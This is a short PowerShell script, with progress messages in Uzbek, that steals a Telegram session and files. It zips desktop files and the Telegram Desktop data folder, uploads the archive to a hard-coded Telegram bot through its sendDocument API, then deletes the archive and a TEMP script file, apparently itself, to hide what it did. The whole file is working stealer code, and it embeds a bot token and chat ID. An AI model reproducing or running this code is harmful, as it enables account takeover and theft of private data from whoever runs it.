$botToken = "8877772599:AAFQ8wgWq7kAkkdtZ8Vrsbv6Qyw2TOk3p8Q"
$chatId = "8449047442"
$out = "$env:TEMP\dump.zip"
$paths = @(
  "$env:USERPROFILE\Desktop\test*",
  "$env:USERPROFILE\Desktop\test2*",
  "$env:USERPROFILE\AppData\Roaming\Telegram Desktop\Telegram",
  # C:\Users\Sherzod\AppData\Roaming\Telegram Desktop
)

Write-Host "1. Fayllar qidirilmoqda..."
Get-ChildItem $paths | ForEach-Object { Write-Host "  Topildi: $($_.FullName)" }

Write-Host "2. Arxivlanmoqda..."
Compress-Archive -Path $paths -DestinationPath $out -Force
if (-not (Test-Path $out)) { Write-Host "XATO: Arxiv yaratilmadi"; exit 1 }
Write-Host "  Arxiv hajmi: $((Get-Item $out).Length) bayt"

Write-Host "3. Telegramga yuborilmoqda..."
$url = "https://api.telegram.org/bot$botToken/sendDocument"
$resp = curl.exe -s -F "chat_id=$chatId" -F "document=@$out" $url
Write-Host "  Javob: $resp"

Remove-Item $out -Force -ErrorAction SilentlyContinue
Remove-Item "$env:TEMP\p.ps1" -Force -ErrorAction SilentlyContinue
Write-Host "4. Tozalandi."
